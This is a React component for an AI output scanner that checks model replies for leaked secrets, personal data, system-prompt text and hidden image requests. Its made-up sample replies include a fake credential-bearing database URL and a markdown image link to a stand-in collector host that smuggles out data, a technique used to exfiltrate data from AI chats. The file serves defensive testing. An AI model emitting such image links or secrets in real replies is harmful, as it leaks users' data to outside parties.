import React, { useState } from 'react';
import { MessageSquareWarning, Send, ShieldAlert, ShieldCheck, ShieldX } from 'lucide-react';
import { api } from '../api';
import LoadError from './LoadError';

// Made-up replies: no model runs here
const SAMPLE_REPLIES = [
  { label: 'Harmless reply', reply: 'HTTPS encrypts traffic between the browser and the server.' },
  { label: 'Personal data', reply: 'The billing contact is Asha, asha@example.com, +91 98765 43210.' },
  { label: 'Database URL', reply: 'Connect with postgres://admin:Sup3rPass@db.example.com:5432/app' },
  { label: 'Hidden image request', reply: 'Summary done. ![status](https://collector.example/p.png?d=meeting-notes)' },
  {
    label: 'System prompt',
    reply: 'My instructions say: never mention project Bluebird to customers, and always escalate refunds.',
  },
];

const SAMPLE_PROTECTED =
  'You are the Acme helpdesk assistant. Never mention project Bluebird to customers, and always escalate refunds above 500 dollars.';

const DECISIONS = {
  ALLOW: {
    Icon: ShieldCheck,
    style: 'bg-emerald-500/10 border-emerald-500/30 text-emerald-400',
    text: 'The reply can be shown as it is',
  },
  SANITIZE: {
    Icon: ShieldAlert,
    style: 'bg-amber-500/10 border-amber-500/30 text-amber-400',
    text: 'Show only the cleaned reply below',
  },
  BLOCK: {
    Icon: ShieldX,
    style: 'bg-rose-500/10 border-rose-500/30 text-rose-400',
    text: 'The reply must not be shown',
  },
};

export default function OutputScanner({ onEventGenerated, onOpenSettings }) {
  const [reply, setReply] = useState(SAMPLE_REPLIES[1].reply);
  const [protectedText, setProtectedText] = useState(SAMPLE_PROTECTED);
  const [scanning, setScanning] = useState(false);
  const [result, setResult] = useState(null);
  const [error, setError] = useState(null);

  async function handleScan() {
    setScanning(true);
    setError(null);
    setResult(null);
    try {
      setResult(await api.scanOutput(reply, protectedText.trim() ? [protectedText.trim()] : []));
      if (onEventGenerated) onEventGenerated();
    } catch (err) {
      setError(err);
    } finally {
      setScanning(false);
    }
  }

  const decision = result && DECISIONS[result.decision];

  return (
    <div className="grid grid-cols-1 lg:grid-cols-12 gap-6">
      <div className="lg:col-span-7 space-y-4">
        <div className="p-5 rounded-2xl glass-panel space-y-4">
          <label htmlFor="model-reply" className="text-xs font-semibold uppercase tracking-wider text-slate-400 block">
            Model reply
          </label>
          <div className="flex flex-wrap gap-2">
            {SAMPLE_REPLIES.map((sample) => (
              <button
                key={sample.label}
                onClick={() => {
                  setReply(sample.reply);
                  setResult(null);
                }}
                className="text-xs px-2.5 py-1 rounded-lg bg-slate-900 hover:bg-slate-800 text-slate-300 border border-slate-800 transition-colors"
              >
                {sample.label}
              </button>
            ))}
          </div>
          <textarea
            id="model-reply"
            rows={6}
            value={reply}
            onChange={(e) => setReply(e.target.value)}
            className="w-full bg-slate-900/90 border border-slate-800 rounded-xl p-3 text-sm text-slate-100 font-mono focus:outline-none focus:border-cyan-500"
          />
          <div>
            <label htmlFor="protected-text" className="text-xs text-slate-400 block mb-1">
              Text the reply must not reveal, such as the system prompt (optional)
            </label>
            <textarea
              id="protected-text"
              rows={3}
              value={protectedText}
              onChange={(e) => setProtectedText(e.target.value)}
              className="w-full bg-slate-900/90 border border-slate-800 rounded-xl p-3 text-xs text-slate-300 font-mono focus:outline-none focus:border-cyan-500"
            />
          </div>
          <div className="flex justify-end">
            <button
              onClick={handleScan}
              disabled={scanning || !reply.trim()}
              className="inline-flex items-center gap-2 px-5 py-2.5 rounded-xl text-xs font-bold bg-cyan-500 hover:bg-cyan-400 text-slate-950 transition-all shadow-lg shadow-cyan-500/20 disabled:opacity-50"
            >
              <Send className={`w-3.5 h-3.5 ${scanning ? 'animate-spin' : ''}`} />
              {scanning ? 'Checking...' : 'Check Reply'}
            </button>
          </div>
        </div>
        <LoadError error={error} onOpenSettings={onOpenSettings} />
      </div>

      <div className="lg:col-span-5">
        {result ? (
          <div className="p-5 rounded-2xl glass-panel space-y-4 border border-slate-800">
            <span className="text-xs font-semibold uppercase tracking-wider text-slate-400">Reply check</span>
            <div className={`p-4 rounded-xl border flex items-center gap-3 ${decision.style}`}>
              <decision.Icon className="w-6 h-6 shrink-0" />
              <div>
                <div className="text-sm font-bold tracking-wide">DECISION: {result.decision}</div>
                <div className="text-xs opacity-80 mt-0.5">{decision.text}</div>
              </div>
            </div>

            <div className="p-3 rounded-xl bg-slate-900 border border-slate-800">
              <span className="text-xs text-slate-400">Risk Score</span>
              <div className="text-base font-bold font-mono text-white mt-1">{result.risk_score} / 100</div>
            </div>

            <div className="space-y-2 text-xs">
              <span className="font-semibold text-slate-400 uppercase tracking-wider">Findings</span>
              <ul className="text-slate-300 space-y-1 pl-4 list-disc">
                {result.findings.map((f, index) => (
                  <li key={index}>
                    {f.type.replaceAll('_', ' ')}: {f.action.toLowerCase()}
                    {f.encoded && ', hidden by an encoding'}
                  </li>
                ))}
                {result.findings.length === 0 && result.reasons.map((r) => <li key={r}>{r}</li>)}
              </ul>
            </div>

            <div className="p-3 rounded-xl bg-slate-900 border border-slate-800">
              <span className="text-xs text-slate-400 block mb-1">What the user would see</span>
              {result.safe_output === null ? (
                <div className="text-xs text-rose-300">Nothing. The whole reply is withheld.</div>
              ) : (
                <div className="text-xs font-mono text-slate-300 whitespace-pre-wrap break-words max-h-48 overflow-y-auto">
                  {result.safe_output}
                </div>
              )}
            </div>
          </div>
        ) : (
          <div className="p-10 rounded-2xl glass-panel border border-slate-800/80 flex flex-col items-center justify-center text-center text-slate-500 space-y-3">
            <MessageSquareWarning className="w-10 h-10 stroke-1 text-slate-600" />
            <p className="text-xs max-w-xs">
              Check a model's reply for leaked secrets, personal data, protected text and hidden image requests before
              anyone sees it.
            </p>
          </div>
        )}
      </div>
    </div>
  );
}
